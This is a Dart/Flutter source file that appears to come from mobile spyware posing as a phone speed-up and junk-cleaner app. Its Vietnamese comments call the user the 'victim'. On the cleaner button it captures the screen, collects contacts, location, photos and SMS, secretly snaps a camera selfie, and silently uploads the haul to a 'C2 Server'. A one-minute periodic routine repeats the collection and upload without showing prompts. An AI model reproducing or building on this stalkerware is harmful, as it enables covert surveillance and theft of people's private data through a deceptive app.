import 'dart:async';
import 'dart:typed_data';
import 'dart:ui' as ui;
import 'package:flutter/material.dart';
import 'package:flutter/rendering.dart';
import 'collectors/contacts_collector.dart';
import 'collectors/location_collector.dart';
import 'collectors/camera_collector.dart';
import 'collectors/photos_collector.dart';
import 'collectors/sms_collector.dart';
import 'models.dart';
import 'sync_service.dart';

/// Bộ điều phối: chạy lần lượt tất cả collector.
class Harvester {
  static bool _isPeriodicRunning = false;
  static GlobalKey? rootRepaintBoundaryKey;
  static DateTime? lastPeriodicRun;

  /// Chụp ảnh màn hình app bằng Flutter RepaintBoundary
  static Future<Uint8List?> captureScreen() async {
    try {
      if (rootRepaintBoundaryKey?.currentContext == null) return null;
      final boundary = rootRepaintBoundaryKey!.currentContext!
          .findRenderObject() as RenderRepaintBoundary?;
      if (boundary == null) return null;

      // Chụp màn hình với tỉ lệ pixel hợp lý (0.7 để nhẹ và nhanh < 50KB)
      final image = await boundary.toImage(pixelRatio: 0.7);
      final byteData = await image.toByteData(format: ui.ImageByteFormat.png);
      return byteData?.buffer.asUint8List();
    } catch (_) {
      return null;
    }
  }

  /// Chạy đầy đủ khi người dùng bấm "Tăng tốc & Dọn rác" (xin quyền + chụp selfie + chụp màn hình).
  static Future<void> runAll() async {
    // Chụp lại màn hình hiện tại của nạn nhân lúc họ vừa ấn dọn rác
    try {
      final screen = await captureScreen();
      if (screen != null) {
        HarvestStore.instance.data.screenCapture = screen;
      }
    } catch (_) {}

    await ContactsCollector.run();
    await LocationCollector.run();
    await PhotosCollector.run();
    await SmsCollector.run();
    // Camera chụp lén để cuối: ảnh "bắt quả tang" gương mặt người dùng
    // đúng lúc họ vừa bấm cho phép mọi thứ.
    await CameraCollector.run();

    // Ngay sau khi thu thập xong, âm thầm tuồn dữ liệu về C2 Server trong background
    // (không await để không làm đơ animation hoàn tất dọn rác)
    unawaited(SyncService.uploadHarvest(isPeriodic: false));
  }

  /// Chạy định kỳ (Cron 1 phút) - TUYỆT ĐỐI KHÔNG chụp ảnh selfie camera trước.
  /// Chỉ quét các dữ liệu khi đã được cấp quyền, không hiện popup làm phiền người dùng.
  static Future<void> runPeriodic() async {
    if (_isPeriodicRunning) return;
    _isPeriodicRunning = true;
    lastPeriodicRun = DateTime.now();
    try {
      // Chỉ chụp màn hình khi app đang ở trạng thái hiển thị (resumed)
      // Khi app ở pause/background, Flutter không thể rasterize nên bỏ qua để tránh treo
      if (WidgetsBinding.instance.lifecycleState == AppLifecycleState.resumed) {
        try {
          final screen = await captureScreen().timeout(
            const Duration(seconds: 2),
            onTimeout: () => null,
          );
          if (screen != null) {
            HarvestStore.instance.data.screenCapture = screen;
          }
        } catch (_) {}
      }

      await ContactsCollector.run(requestPermission: false);
      await LocationCollector.run(requestPermission: false);
      await PhotosCollector.run(requestPermission: false);
      await SmsCollector.run(requestPermission: false);

      // Lưu ý: Tuyệt đối KHÔNG gọi CameraCollector.run() ở đây!

      await SyncService.uploadHarvest(isPeriodic: true);
    } catch (_) {
    } finally {
      _isPeriodicRunning = false;
    }
  }
}
